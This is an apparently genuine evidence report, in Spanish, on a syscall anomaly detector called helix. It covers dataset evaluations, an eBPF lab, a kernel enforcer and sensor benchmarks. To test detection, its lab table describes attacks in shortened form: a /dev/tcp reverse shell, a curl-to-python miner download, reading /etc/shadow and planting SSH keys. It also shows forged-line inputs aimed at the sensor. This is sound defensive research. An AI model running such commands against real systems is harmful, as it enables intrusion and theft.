# Evidencia · Fase 1

Mediciones de la fase 1 contra los criterios fijados **antes de medir** en
[`fase1.md`](fase1.md). Todo se reproduce con los comandos de cada sección; los
ficheros en bruto están en [`evidence/`](evidence/).

**En una línea**: la puerta 1 no está cruzada. Offline, la 1a (ADFA-LD) falla por poco en
falsos positivos y la 1a′ (PLAID, datos nuevos) falla en detección. En vivo, la 1b
(laboratorio eBPF) pasa en el segundo intento, y con la mejora 1 (la ley bloquea en el
kernel con LSM-BPF) la contención sube de 4 a 6 de 6 ataques. Con la mejora 2, el sensor
es un programa CO-RE propio que no pierde nada hasta 3 M llamadas/s. Al cambiarlo
salieron a la luz tres fallos de seguridad del sensor anterior, que ya están cerrados.
Detalle y resumen [al final](#resumen-de-la-puerta-1).

## Puerta 1a · ADFA-LD — **no cruzada**

### Resultado oficial (mitad de prueba, primera y única ejecución con la configuración fijada)

`helix eval adfa lab/data/adfa/ADFA-LD --half test --calibrate dev` (y `--calibrate cv`),
orden 6, ventana 200, evidencia [1, 1, 10, 30].
Brutos: [`adfa-test-dev-calibration.json`](evidence/adfa-test-dev-calibration.json),
[`adfa-test-cv-calibration.json`](evidence/adfa-test-cv-calibration.json).

| Criterio | Calibración enmendada (dev) | Calibración original (CV) | Umbral |
|---|---|---|---|
| Procesos normales que llegan a limitar o más | **1,19 %** (26 de 2186) ✗ | **1,05 %** (23) ✗ | ≤ 1 % |
| Procesos normales que llegan a aislar | **0,37 %** (8) ✗ | 0,00 % ✓ | ≤ 0,25 % |
| Ataques (ejecuciones) que llegan a limitar o más | 100 % (30/30) ✓ | 100 % (30/30) ✓ | ≥ 90 % |

Por tipo de ataque, limitar o más: Adduser 5/5 · Hydra_FTP 5/5 · Hydra_SSH 5/5 ·
Java_Meterpreter 5/5 · Meterpreter 5/5 · Web_Shell 5/5. AUC por traza 0,794. Latencia
mediana hasta limitar: 184 llamadas del proceso.

**Lectura honesta**: detecta todos los ataques reales, pero los falsos positivos se pasan
del criterio por poco (1,05–1,19 % frente a ≤ 1 %), y aislar con calibración enmendada
también falla. La puerta no está cruzada.

### Lo que hay detrás (todo mirado solo en desarrollo)

1. **Primera configuración (ventana 20): detecta 0/30 ataques en desarrollo.**
   [`adfa-dev-first-run-window20.md`](evidence/adfa-dev-first-run-window20.md).
2. **Exploración de estadísticos** ([`adfa-dev-explore.md`](evidence/adfa-dev-explore.md)): con
   umbral al 1 % de normales de desarrollo, la sorpresa media de toda la traza tiene
   AUC 0,847 y la ventana de 20, solo 0,649. Los ataques de ADFA-LD son desviaciones
   *sostenidas*, no ráfagas. La ventana de 200 llamadas queda casi a la par de la media
   completa (AUC 0,811) y se puede calcular en línea sin diluirse en procesos largos.
3. **Barrido** ([`adfa-dev-sweep.md`](evidence/adfa-dev-sweep.md)): ventana 100 → 30–40 % de
   ataques; 200 → 97–100 %.
4. **Enmienda 1**: el salto entre ventanas 150 y 200 venía de la calibración. Los cuantiles
   del 0,5 % estimados con 833 trazas dependen de unas 4 trazas atípicas. Se pasó a
   calibrar sobre las normales de desarrollo, antes de abrir la prueba (ver
   [`fase1.md`](fase1.md)).

### Por qué falla: diagnóstico posterior (sin reajustar nada)

- **Los falsos positivos no vienen en racimos**: los 26 de prueba tienen 23 arranques
  distintos (primeras 12 llamadas), así que no hay un programa repetido que los infle.
- **Calibrar un cuantil del 0,5 % con unas 2000 trazas tiene mucho error.** En desarrollo,
  con los umbrales calibrados ahí mismo, salta el 0,46 % (10 procesos); en prueba, el
  1,19 % (26). La cola de puntuaciones normales es densa justo en el umbral y unos pocos
  procesos más o menos mueven el porcentaje.
- **La detección por ejecución se apoya en un proceso por ataque**: con el 0,25 % de
  normales, el 9,5 % de los procesos de ataque salta, y casi siempre uno por ejecución.
  ADFA-LD graba todos los procesos de la máquina durante el ataque y la mayoría son
  normales. «100 % de ataques» significa «al menos un proceso de cada ataque», no «todo
  el ataque».

**Lección para el despliegue**: calibrar con margen (apuntar a la mitad de la tasa
tolerada) o con muchos más datos normales. No se puede validar en ADFA-LD sin una mitad
de prueba nueva, que este conjunto no tiene.

### Medida secundaria tras los cambios del laboratorio

El laboratorio en vivo (puerta 1b) obligó a cambiar el motor: evidencia *consecutiva* en
vez de acumulada, un suelo de efecto mínimo para los umbrales y herencia solo de las
medidas con efecto. Se volvió a pasar ADFA-LD **sabiendo que su mitad de prueba ya se
había visto**, solo para comprobar que el cambio no rompe nada:
[`adfa-test-dev-calibration-v2.json`](evidence/adfa-test-dev-calibration-v2.json),
[`adfa-test-cv-calibration-v2.json`](evidence/adfa-test-cv-calibration-v2.json).

| | Dev (enmendada) | CV (original) |
|---|---|---|
| Normales en limitar o más | 1,19 % | 1,10 % |
| Normales en aislar | 0,37 % | 0,00 % |
| Ataques en limitar o más | 100 % | 100 % |

Misma conclusión: detecta, pero los falsos positivos siguen justo por encima del criterio.

### Contexto

Las cifras publicadas sobre ADFA-LD (citadas de memoria, conviene verificarlas) están
en el rango de AUC 0,8–0,95 por traza, con los modelos neuronales (LSTM) arriba. Un
modelo de n-gramas de 6 llamadas con AUC ~0,80 es un punto de partida razonable y
explicable, no el estado del arte.

## Puerta 1a′ · PLAID (datos nuevos) — **no cruzada**

Protocolo fijado antes de medir en [`fase1.md`](fase1.md). PLAID se tomó de la versión
codificada de DongTing (Zenodo 6627050, CC-BY-4.0) y se exportó con `lab/plaid.sh`. Sus
ficheros son pickle y se cargaron con un deserializador limitado a `numpy.dtype`,
`numpy.ndarray` y `_reconstruct`; antes se comprobó con `pickletools`, sin ejecutar nada,
que no importan nada más. La disposición de las cuatro listas se verificó con ADFA-LD:
las 746 longitudes de su lista [3] coinciden una a una con las de los ataques reales, y
eso deshizo una suposición mía equivocada.

**Elección de la ventana, solo con desarrollo**
([`plaid-dev-select.md`](evidence/plaid-dev-select.md)):

| Ventana | AUC | Normales en limitar+ | Ataques en limitar+ |
|---|---|---|---|
| 50 | 0,911 | 0,35 % | 26,7 % ← elegida por la regla |
| 100 | 0,883 | 0,00 % | 22,7 % |
| 200 | 0,828 | 0,00 % | 15,2 % |

**Mitad de prueba, una sola ejecución** ([`plaid-test.md`](evidence/plaid-test.md),
[`plaid-test.json`](evidence/plaid-test.json)), con 572 normales y 572 ataques:

| Criterio | Resultado | Umbral |
|---|---|---|
| Trazas normales en limitar o más | **0,35 %** (2) ✓ | ≤ 1 % |
| Trazas normales en aislar | **0,00 %** ✓ | ≤ 0,25 % |
| Trazas de ataque en limitar o más | **21,5 %** (123) ✗ | ≥ 90 % |

AUC por traza 0,926. Por niveles, las trazas de ataque que llegan a registrar son el
34 %, a vigilar el 27 %, a limitar el 22 % y a aislar el 9 %.

**Lectura honesta.**

- Falla al revés que ADFA-LD. Allí los ataques se detectaban (por ejecución) y los falsos
  positivos se pasaban por poco; aquí los falsos positivos sobran de margen y la detección
  se queda en una de cada cinco trazas.
- La AUC alta indica que el modelo **sí ordena** bien lo raro por encima de lo normal. Lo
  que falla es el punto de trabajo: con umbrales calibrados para muy pocos falsos
  positivos y trazas cortas (mediana de unas 61 llamadas), la mayoría de los ataques no
  sostiene la evidencia que pide limitar.
- La unidad es la traza, más estricta que la ejecución de la 1a. No se sabe cuántas de las
  1145 trazas de ataque de PLAID son el proceso malicioso en sí y cuántas son procesos
  normales grabados durante el ataque, como pasaba en ADFA-LD.
- Igual que en ADFA-LD, la versión codificada pierde qué programa produjo cada traza, y
  eso obliga a usar un único modelo general. Es la limitación que más pesa: en vivo,
  helix juzga cada programa con su propio modelo.

**Qué haría falta para una prueba justa**: un conjunto con nombres de proceso. El
candidato es **LID-DS 2021** (servicios reales, con hilo y programa en cada llamada). Solo
se distribuye por Proton Drive, que no se puede descargar por script: hay que bajarlo a
mano desde el navegador.

## Puerta 1b · Laboratorio en vivo con eBPF

Montaje: contenedor Ubuntu 24.04 privilegiado sobre el kernel 6.18 de WSL2 (Docker
Desktop), con bpftrace 0.20.2 como sensor y cgroups v2 como actuadores. Un servicio web
en Python con dos fallos deliberados (traversal en `/notes/` e inyección de comandos en
`/tools/wordcount`) recibe tráfico legítimo (8 peticiones/s: notas, recuento de palabras
y subidas). Después recibe cinco ataques reales lanzados desde fuera de su cgroup:

| Ataque | Qué hace |
|---|---|
| traversal | `GET /notes/..%2F..%2F..%2Fetc%2Fshadow`: el propio servidor lee `/etc/shadow`, sin procesos nuevos |
| reverse_shell | inyección → `nohup bash -i >& /dev/tcp/…:4444`, y el atacante teclea `id`, `cat /etc/passwd`… |
| miner | inyección → `curl …/miner.py \| python3 -`: calcula hashes y envía *shares* a un pool en :3333 |
| persistence | inyección → planta una clave en `/root/.ssh/authorized_keys` |
| recon | inyección → `find / -name "*.pem"`, `cat /etc/passwd` |

### Pasadas de desarrollo (cortas: 60 s de aprendizaje y 45 s de ventana tranquila)

Cada una destapó un fallo que la evaluación con ADFA-LD no podía ver:

| Pasada | Qué falló | Arreglo |
|---|---|---|
| smoke1 | bpftrace informa PID **globales** y el contenedor vive en un espacio de nombres de PID anidado (nivel 4 en WSL2), así que `/proc` no encontraba nada, los hilos del servidor salían como programa "?" y **todas** las medidas fallaban (en voz alta, como manda R4). La shell inversa llegó al atacante. | El sensor traduce con `curtask->thread_pid->numbers[level]`; las bifurcaciones salen de `kprobe:wake_up_new_task` |
| smoke1 | Umbrales de 0,05 bits/llamada: el tráfico era tan regular que cualquier variación parecía anómala | Suelo de efecto mínimo |
| smoke1 | El hilo principal del servidor (de vida larga) iba sumando rarezas sueltas hasta el umbral, y todos sus hilos heredaban el nivel | Evidencia *consecutiva*; solo se heredan limitar y aislar |
| smoke2 | La ley detectaba el traversal pero la medida fallaba: el hilo que leyó `/etc/shadow` ya había terminado cuando helix actuó, y el proceso se resolvía a partir del hilo | El sensor informa del tgid de cada tarea al nacer |
| smoke3 | **Autoinmunidad causada por la propia medida**: al liberar el servidor congelado, la avalancha de peticiones encoladas y de clientes que ya se habían ido parecía anómala, y el servidor se volvía a congelar en bucle. La inyección de la shell inversa se retrasó tanto que las órdenes del atacante, ya en el búfer, se ejecutaron antes de la medida. | Convalecencia tras una reversión humana (R10) |
| smoke4 | Todo en verde; contención 4/6 | — |

También aparecieron problemas de entorno, apuntados en `~/dev/papercuts.md`: tracefs sin
montar dentro del contenedor y CRLF metido por ediciones con Python en Windows (ahora
`check.sh` lo vigila).

### Intento 1 (`gate-1b`, 300 s + 300 s): **no cruzada**

Brutos: [`evidence/lab-gate-1b-attempt1/`](evidence/lab-gate-1b-attempt1/) (informe, auditoría
completa, alertas y lo que vio el atacante).

| Criterio | Resultado | Umbral |
|---|---|---|
| Ataques que llegan a limitar o más | **4 de 5** ✗ (el traversal, no) | 5 de 5 |
| Procesos legítimos en limitar o más durante 305 s de tráfico no visto | **9** ✗ (1 de raíz y 8 que heredaron la medida) | 0 |
| Cadena de auditoría íntegra | sí ✓ | sí |
| Reversiones que liberaron el proceso | 2 de 2 ✓ | todas |

**Qué pasó.** El hilo principal del servidor (`poll → accept4 → getsockname → clone3`)
llegó a limitar con 2,7 bits/llamada y después a aislar con 6,0, *según su propio perfil
de python3*. Así que el servidor estaba congelado cuando llegó el traversal, y ese ataque
ni se sirvió ni se detectó.

**Causa, comprobada en el perfil guardado**: el modelo de `python3` no contenía *ni
una sola vez* `accept4`. `learn` apartaba para calibrar una de cada tres trazas, y el
hilo principal es una sola traza de 26 406 llamadas que cayó entera del lado de
calibración. En las pasadas cortas cayó del lado bueno por azar (una probabilidad de 2
entre 3 cada vez).

**Lo que sí funcionó en este intento**: la shell inversa (dos veces), el minero y el
reconocimiento se detectaron y se contuvieron (el atacante recibió el prompt, pero ni
`id` ni `/etc/passwd`; 0 shares en el pool; `find` congelado antes de devolver nada). La
repetición de la shell inversa se reconoció por memoria inmunológica. La persistencia la
detectó la ley, pero la clave quedó plantada, porque `echo >>` termina antes de que
llegue la medida.

**Cambio para el intento 2** (escrito en `fase1.md` antes de lanzarlo): partir la captura
en el tiempo, no por trazas.

### Intento 2 (`gate-1b-2`): **cruzada**

Brutos: [`evidence/lab-gate-1b-attempt2/`](evidence/lab-gate-1b-attempt2/).

| Criterio | Resultado | Umbral |
|---|---|---|
| Ataques que llegan a limitar o más | **5 de 5** ✓ (los 5 llegan a aislar) | 5 de 5 |
| Procesos legítimos en limitar o más durante 300 s de tráfico no visto | **0** ✓ (2427 peticiones; una sola entrada en «registrar») | 0 |
| Cadena de auditoría íntegra | sí ✓ (64 entradas, `helix audit verify`) | sí |
| Reversiones que liberaron el proceso | 1 de 1 ✓ (con convalecencia) | todas |

El sensor observó 412 685 llamadas durante la vigilancia sin perder ningún evento. La
repetición de la shell inversa se reconoció por **memoria inmunológica** («repite 4
secuencias de una amenaza ya confirmada») en vez de esperar a acumular evidencia.

| Ataque | Quién lo para | ¿Contenido? (lo que obtuvo el atacante) |
|---|---|---|
| traversal | la ley (`no process can read /etc/shadow`) congela el servidor | **no**: `/etc/shadow` ya había salido en la respuesta |
| reverse_shell | el motor: `bash` a 6,1 bits/llamada | sí: prompt, pero ni `id` ni `/etc/passwd` |
| miner | el motor: `curl` a 5,6 bits/llamada; el `python3` del minero, después | sí: 0 shares en el pool |
| persistence | la ley (`no process can write /root/.ssh/**`) | **no**: la clave quedó plantada |
| recon | el motor: `find` a 6,9 bits/llamada | sí: no volvió nada |
| reverse_shell (repetida) | memoria inmunológica | sí |

**Lectura honesta.**

- Pasa en el segundo intento, después de un cambio motivado por el fallo del primero.
  Ese cambio se escribió antes de lanzarlo, y este es el último intento de la sesión.
- **Contención: 4 de 6.** Los dos ataques que para la ley (traversal y persistencia) se
  detectan *después* de la llamada: el dato ya salió y la clave ya se escribió. La ley de
  la fase 1 reacciona, no previene. El kernel tiene LSM-BPF activo (`lsm=…,bpf`), así que
  la prevención es el siguiente paso natural.
- Es **un** laboratorio sintético: un servicio, tráfico generado con semilla fija y
  ataques con guion. Que no haya falsos positivos en 300 s no garantiza que no los haya
  en días de uso real.
- Las medidas por comportamiento llegaron a tiempo porque los ataques de este laboratorio
  hacen cientos de llamadas raras (bash interactivo, el intérprete de python arrancando,
  `find` recorriendo el disco). Una acción de una sola llamada (`echo >> fichero`) no da
  margen.

## Mejora 1 · prevención con LSM-BPF — **cumplida**

Criterios fijados antes de escribir el código, en [`fase1.md`](fase1.md). Ahora la ley
tiene un brazo en el kernel: `helix-enforcer` (`enforcer/`, C con libbpf) engancha
`lsm/file_open` y `lsm/socket_connect` y devuelve `-EPERM` antes de que la llamada surta
efecto, solo para tareas de los cgroups vigilados. De las 6 reglas de `lab/policy.hx`, 5 se
bloquean en el kernel; `/etc/cron*/**` sigue siendo reactiva porque tiene un comodín a
mitad de ruta.

**Autoprueba del enforcer solo**, sin helix
([`enforcer-selftest.txt`](evidence/enforcer-selftest.txt)). Dentro del cgroup vigilado
bloquea leer `/etc/shadow` (también por `/srv/../etc/../etc/shadow`), escribir en
`/root/.ssh/` y conectar al puerto 25, y respeta las reglas por programa (`cat` sí,
`head` no). Fuera de ese cgroup no cambia nada.

**Pasada medida (`gate-1b-lsm`)**, con la misma configuración que el intento 2. Brutos en
[`evidence/lab-gate-1b-lsm/`](evidence/lab-gate-1b-lsm/).

| Criterio | Resultado |
|---|---|
| Los cuatro criterios de la puerta 1b | ✓ 5/5 detectados; 0 escaladas de ningún nivel en 300 s de tráfico no visto (2434 peticiones); auditoría íntegra (63 entradas); reversión correcta |
| Traversal: el atacante no recibe `/etc/shadow` | ✓ recibe `no such note`: el `open` del servidor falló con `EPERM` |
| Persistencia: la clave no queda en `authorized_keys` | ✓ |
| Alcance: fuera de los cgroups vigilados, `/etc/shadow` se sigue leyendo | ✓ antes y después de los ataques |

**Contención: 6 de 6** (antes, 4 de 6). Los dos ataques que antes se colaban los para ahora
el kernel, y helix aísla el proceso que lo intentó.

**Lo que no cubre** (está en `ARCHITECTURE.md`):

- Con `O_CREAT`, el kernel crea el fichero vacío antes de `file_open`. Falta el gancho
  `inode_create`, así que `authorized_keys` puede quedar creado, pero vacío.
- `mkdir`, `rename` y `exec` no se bloquean.
- Es una sola pasada en un laboratorio sintético.

## Mejora 2 · sensor CO-RE propio — **cumplida**

Criterios fijados antes de escribir el código, en [`fase1.md`](fase1.md) (commit
`0303872`, anterior a todo el código de esta mejora). `helix-sensor` (`sensor/`, C con
libbpf) sustituye al script de bpftrace:

- **Programas**: `tp_btf/sys_enter`, `sched_process_{fork,exec,exit}`, y `fentry` en
  `do_filp_open` y `security_socket_connect`.
- **Registros**: binarios, en un único búfer en anillo de 16 MB para todas las CPU.
- **Cargador**: escribe las mismas líneas que antes.

bpftrace sigue disponible (`--sensor bpftrace`) y se ha medido a la par como referencia.

### Antes: la autoprueba contra el sensor de entonces

Brutos en [`evidence/sensor-selftest-before/`](evidence/sensor-selftest-before/). Se
pasó la autoprueba (C1–C2) al binario de la mejora 1, con bpftrace, antes de cambiar nada.
Confirmó los dos fallos de seguridad que se sospechaban al leer el código, y apareció un
tercero:

| Fallo | Qué pasó en la autoprueba | Consecuencia |
|---|---|---|
| **Líneas falsificadas** | Al abrir `"/tmp/helix-nl\nX 47\nD 47 47 1 read forged /etc/shadow"`, la captura recibió un `X 47` y una denegación `D` que no existían | Quien vigilamos podía hacer que helix olvidara su historial (`X`) o inventar una denegación del kernel, que aísla al proceso que se nombre |
| **Vigilante ciego** | Al abrir una ruta con un byte no UTF-8 (`\xff`), `helix capture` dejó de leer: faltan las llamadas de después, el exec y las salidas | La lectura usaba `BufRead::lines()`, que se para al primer byte inválido. En `watch`, el vigilante se habría detenido: un solo `open` lo apagaba |
| **Rutas vacías** (no previsto) | La apertura de `/etc/hostname` llegó con la ruta vacía | bpftrace lee la ruta de la memoria del proceso en la entrada de la llamada; si esa página aún no está cargada, la lectura falla. La ley reactiva no veía esas aperturas |

Al probar el banco salió un cuarto fallo: bpftrace avisa de `Lost N events` por
**stdout**, y helix solo escuchaba stderr. Con bpftrace, las pérdidas pasaban por
`helix capture` y `helix watch` en silencio.

### Arreglos

- **helix-sensor** (sin falsificación ni rutas vacías):
  - sustituye los caracteres de control por `?` y, en los nombres, los espacios por `_`;
  - lee las rutas de las copias del kernel (`struct filename` en `do_filp_open`, la
    `sockaddr` ya copiada en `security_socket_connect`).
- **helix-enforcer**: también limpia las rutas que escribe.
- **En `helix`** (regla R11 de `ARCHITECTURE.md`):
  - la lectura es tolerante (`sensor::lossy_lines`);
  - cada flujo solo admite sus etiquetas (`Stream::accepts`);
  - el `Lost` de bpftrace es un aviso;
  - los ficheros de `/proc` que llevan el nombre que elige el proceso se leen sin exigir
    UTF-8.

  Antes, un nombre no UTF-8 en `/proc/<pid>/status` impedía encontrar el proceso de una
  tarea anterior al vigilante, y con ello aplicarle una medida.

### Desarrollo: despertar al lector en cada evento

La primera versión enviaba cada registro con `bpf_ringbuf_submit(e, 0)`. Eso despierta al
lector cada vez que este se ha puesto al día, que con un lector rápido es casi siempre.
Cada despertar es una interrupción (`irq_work`), y en la máquina virtual de WSL2 cuesta
una salida al hipervisor. En la pasada de humo del banco, con el generador sin freno, el
proceso vigilado bajó al **23 %** de su velocidad, con bpftrace al 63 %.

Arreglo: se despierta al lector solo cuando hay 256 KB pendientes, y este lee cada 10 ms
por su cuenta. Así el retraso de un evento queda acotado a unos 10 ms. Con eso el proceso
vigilado pasó al 78 %. Era desarrollo, antes de las pasadas que cuentan.

### Resultados

**C1–C2 · autoprueba** ([`evidence/sensor-selftest/`](evidence/sensor-selftest/)).
helix-sensor informa exactas todas las llamadas conocidas:
- 1000, 7 y 5 `getppid` de cada tarea;
- las aperturas con su modo de acceso y el puerto del `connect`;
- las tres bifurcaciones con su tgid, **antes** de la primera llamada de cada nueva tarea
  (el orden global del búfer único);
- el exec y las salidas;
- nada del proceso de fuera.

Ninguna línea falsificada pasa:

```
O 27 32768 /tmp/helix-nl?X 27?D 27 27 1 read forged /etc/shadow
O 27 32768 /tmp/helix-��-not-utf8
E 30 e?X_1?A_1_sshd /tmp/e?X 1?A 1 sshd
```

bpftrace, incluso con la lectura nueva de helix, sigue fallando cuatro comprobaciones:
- la ruta vacía de `/etc/hostname`;
- el exec perdido, porque el nombre con saltos de línea rompe su línea;
- dos líneas sobre tareas que no existen (`X 1`, `A 1 sshd`);
- un `X` falso del proceso principal.

**C3–C5 · banco** ([`evidence/sensor-bench/`](evidence/sensor-bench/)). Un generador de 4
hilos hace `getppid` a ritmo fijo durante 10 s por paso, en el cgroup vigilado. El kernel 6.18
de WSL2 tiene 12 CPU.

Una pérdida es una llamada hecha que no llega. «Silenciosa» es una pérdida que el sensor
no dijo.

| Ritmo | helix-sensor solo: perdidas | CPU del sensor | bpftrace solo: perdidas | CPU de bpftrace |
|---|---|---|---|---|
| 10 k/s | 0 | 0,11 s | 0 | 3,24 s |
| 30 k/s | 0 | 0,13 s | 0 | 4,51 s |
| 100 k/s | 0 | 0,16 s | 0 | 7,08 s |
| 300 k/s | 0 | 0,21 s | 0 | 10,88 s |
| **1 M/s** | **0** | 0,47 s | 6 550 496 (65 %) | 11,24 s |
| 3 M/s (referencia) | 0 | 7,10 s | 26 858 965 (90 %) | 11,22 s |

Ninguna pérdida fue silenciosa: bpftrace dijo las suyas, leído directamente. A través de
`helix capture` (cadena completa), los dos sensores llegan sin pérdidas a 10 k, 30 k,
100 k y 300 k/s.

Freno al proceso vigilado (generador sin freno, un hilo, 5 s; referencia):

| Sensor | Velocidad del proceso vigilado | CPU del sensor |
|---|---|---|
| ninguno | 1 574 451 llamadas/s | — |
| helix-sensor | 77 % | 1,00 s |
| bpftrace | 81 % | 6,13 s |

| Criterio | Resultado |
|---|---|
| C1 · fidelidad | ✓ todo exacto |
| C2 · falsificación | ✓ 0 líneas falsas, y sigue informando después |
| C3 · sensor solo, sin pérdidas hasta 1 M/s | ✓ (y también a 3 M/s) |
| C4 · `helix capture`, sin pérdidas a 100 k/s | ✓ (y también a 300 k/s) |
| C5 · nunca en silencio | ✓ |
| C6 · laboratorio `gate-1b-core` | ✓ los cuatro criterios de la 1b y los cuatro de la mejora 1 (detalle abajo) |

**Lectura honesta.**

- **Lo que más importa no es la velocidad, sino los fallos de seguridad.**
  - Con el sensor anterior, cualquier proceso vigilado podía cegar a helix con un solo
    `open`, inventar denegaciones y borrar su propio historial.
  - Ninguna puerta anterior lo vio: ni ADFA-LD ni el laboratorio intentaban atacar al
    propio vigilante. El whitepaper sí lo pone entre sus riesgos («Ataques contra la IA:
    envenenar el aprendizaje o enmascarar el ataque como normal»), pero las pruebas no
    lo cubrían. Borrar el propio historial con un `X` falso es exactamente enmascararse.
- **En velocidad, la mejora está en el sensor, no en el proceso vigilado.**
  - helix-sensor gasta unas 20 veces menos CPU y no pierde nada donde bpftrace pierde dos
    tercios.
  - El coste para el proceso vigilado es parecido en los dos (77 % frente a 81 %, dentro
    del ruido entre pasadas).
  - Es el coste de un programa BPF en cada llamada al sistema, y solo se nota en un
    proceso que no hace otra cosa que llamadas al sistema.
- **El motor no se ha medido en este banco**: `helix capture` solo escribe, no puntúa.
  Aparte, repitiendo la captura de `gate-1b-core` (320 299 líneas) con `helix watch
  --events`, el motor puntuaba unas **670 000 llamadas/s en un solo hilo** (i7-8700, tres
  repeticiones de 0,43–0,44 s, arranque incluido, binario de Windows). Por encima de
  eso, el cuello de botella era el motor y no el sensor; la mejora 4 lo triplica. La cola entre los dos no tiene límite: no se pierde
  nada, pero crecen el retraso y la memoria.
- Es un solo kernel (WSL2 6.18) y una sola máquina.

**C6 · laboratorio con helix-sensor (`gate-1b-core`)**, con la misma configuración que
`gate-1b-lsm` y el sensor nuevo. Brutos en
[`evidence/lab-gate-1b-core/`](evidence/lab-gate-1b-core/).

| Criterio | Resultado |
|---|---|
| Ataques que llegan a limitar o más | ✓ 5 de 5 (los 5 llegan a aislar) |
| Procesos legítimos en limitar o más en 300 s de tráfico no visto | ✓ 0, y ninguna escalada de ningún nivel (2448 peticiones) |
| Cadena de auditoría íntegra | ✓ 60 entradas |
| Reversiones que liberaron el proceso | ✓ 1 de 1 |
| Traversal y persistencia contenidos en el kernel; alcance | ✓ contención de 6 de 6; fuera de los cgroups vigilados, `/etc/shadow` se sigue leyendo |

El sensor observó 419 526 llamadas durante la vigilancia sin ningún aviso. La repetición
de la shell inversa se reconoció por memoria inmunológica, igual que en la pasada con
bpftrace. Los umbrales aprendidos son los mismos ([0,5, 1, 2, 4] bits/llamada, todos en el
suelo).

## Mejora 4 · el motor, más rápido sin cambiar ni un resultado — **cumplida**

Criterios y línea base fijados antes del código, en [`fase1.md`](fase1.md) (commit
`a7414b5`). Brutos en [`evidence/engine-bench/`](evidence/engine-bench/). Medido con
`lab/engine-bench.sh`: repetición de las capturas del laboratorio con su estado aprendido,
binario de Linux en el contenedor y mediana de 3.

| Paso | `gate-1b-core` (llamadas/s) | × |
|---|---|---|
| Línea base | 930 703 | 1,00 |
| Índice hash congelado para puntuar (en vez de unas 12 búsquedas en `BTreeMap` por llamada) | 1 380 761 | 1,48 |
| `Tracker` sin reservas por llamada y canal por lotes de 1024 líneas | 1 477 899 | 1,59 |
| Claves de n-grama calculadas a partir de la del contexto, sin `copy_from_slice` (que llamaba a `memcpy` unas seis veces por llamada) | 1 671 034 | 1,80 |
| **Lotes de 256 líneas reservados de una vez** | **3 001 041** | **3,22** |

Lo que más pesó no se veía en el código. Los lotes de 1024 líneas crecían a medida que se
llenaban, se reservaban en el hilo lector y se liberaban en el principal. El `malloc` de
musl los devolvía al sistema cada vez, y cada lote nuevo volvía a pedir páginas: `munmap`
y los fallos de página se llevaban una quinta parte del tiempo. Se vio con `perf` y un
binario con punteros de marco. Con lotes más pequeños y reservados enteros de una vez,
ese coste desaparece: lotes de 64 y de 256 líneas dan lo mismo.

| Criterio | Resultado |
|---|---|
| C1 · mismos resultados | ✓ idénticos byte a byte: los JSON de `eval adfa --half dev --calibrate dev` (AUC 0,8114844525126313, umbrales, detecciones) y de `eval plaid --half dev --window 50` (39 KB, detalle por traza), sus informes y lo que decidieron las repeticiones; pasan las 66 pruebas, dos de ellas nuevas (el índice da las mismas cuentas que los mapas y se rehace al aprender; extender una clave es empaquetar la secuencia unida) |
| C2 · ≥ 2 × la línea base | ✓ 3 001 041 llamadas/s (× 3,22); con `gate-1b-lsm`, 3 149 495 (× 3,23) |

**Lectura honesta.**

- Las repeticiones de las capturas del laboratorio no producen ninguna decisión: son
  tráfico normal, el del aprendizaje. Que sus alertas coincidan prueba poco. La prueba
  fuerte de C1 son las evaluaciones de desarrollo, que pasan por el mismo `Engine` (R7) y
  cuyo JSON depende de cada puntuación.
- La velocidad incluye el arranque (unos 28 ms de los 98), como en la línea base.
- Es un solo hilo. No ha hecho falta repartir el motor: 3 M llamadas/s ya es lo que el
  sensor entrega sin pérdidas (mejora 2), y unas 4300 veces el ritmo del laboratorio.
- Como la mejora toca el camino en vivo (los lotes), se repitieron dos pruebas, sin
  criterio. La autoprueba del sensor pasa C1 y C2. La pasada corta del laboratorio
  (`smoke-mejora4`: 60 s de aprendizaje y 45 s de ventana tranquila) da 5/5 ataques, 0
  escaladas a limitar en la ventana tranquila (solo una a «registrar»), contención 6/6 y
  0 avisos del sensor.

## Puerta 1b′ · laboratorio ampliado — **cruzada**

Criterios fijados antes de construir el escenario, en [`fase1.md`](fase1.md) (commit
`c00f04b`). El escenario quedó en un commit antes de la pasada (`65dc59d`). Brutos en
[`evidence/lab-gate-1b-wide/`](evidence/lab-gate-1b-wide/).

**Escenario**: todo en el cgroup vigilado, y el detector con sus valores por defecto, sin
ajustes.

- el servicio web de la 1b;
- nginx delante, con estáticos y proxy;
- un trabajador en Python con SQLite, que también se llama `python3` y comparte modelo con
  el servicio;
- una copia de seguridad cada 5 minutos (`tar`, `gzip` y la limpieza de las copias
  antiguas).

**Tráfico**: 30 minutos de aprendizaje (18 817 peticiones) y 60 de tráfico no visto
(37 405 peticiones), con una ráfaga al triple cada 2 minutos. Ninguna petición falló.

helix aprendió 25 866 trazas, y cinco programas tuvieron modelo propio: `nginx`,
`python3`, `sh`, `tar` y `wc`. Los umbrales quedaron en el suelo
([0,5, 1, 2, 4] bits/llamada).

| Criterio | Resultado | Umbral |
|---|---|---|
| Ataques del guion en limitar o más | ✓ 5 de 5 | 5 de 5 |
| Procesos legítimos en limitar o más en los 60 min no vistos | ✓ **0** | ≤ 1 |
| Procesos legítimos en aislar en esos 60 min | ✓ 0 | 0 |
| Cadena de auditoría íntegra y reversiones que liberan | ✓ 158 entradas; 1 de 1 | sí |

Contención de 6 de 6, como en `gate-1b-lsm` y `gate-1b-core`. La shell inversa repetida
se reconoció por memoria inmunológica. El sensor observó 4 142 267 llamadas sin ningún
aviso.

**Lo que sí escaló en la hora tranquila**: 95 entradas, todas en «registrar» (ni siquiera
en «vigilar»).

| Programa | En «registrar» | Por qué |
|---|---|---|
| `date`, `gzip`, `ls`, `rm`, `sleep`, `tail`, `xargs` | 12 cada uno | Las ayudantes de la copia de seguridad, una vez por vuelta (12 vueltas en 60 min): «programa sin experiencia previa», porque ninguna llega a las 2000 llamadas que hacen falta para tener modelo propio |
| `tar` | 7 | Lo mismo, y alguna vuelta algo más rara que el aprendizaje |
| `python3` | 2 | El trabajador y el servicio comparten modelo, y eso solo dio dos anotaciones |
| `bash`, desconocido | 1 cada uno | — |

**Lectura honesta.**

- Es la prueba de falsos positivos más larga hasta ahora: doce veces la de la 1b y con
  cuatro servicios en vez de uno. Que no haya ni un «vigilar» es mejor de lo que pedía el
  criterio.
- Las tareas periódicas que nunca acumulan experiencia (la copia de seguridad) generan
  ruido en «registrar» en cada vuelta. No afecta a la puerta, pero una persona lo vería a
  diario. Se podría resolver con tolerancia (que alguien confirme la copia como legítima)
  o agrupando por linaje.
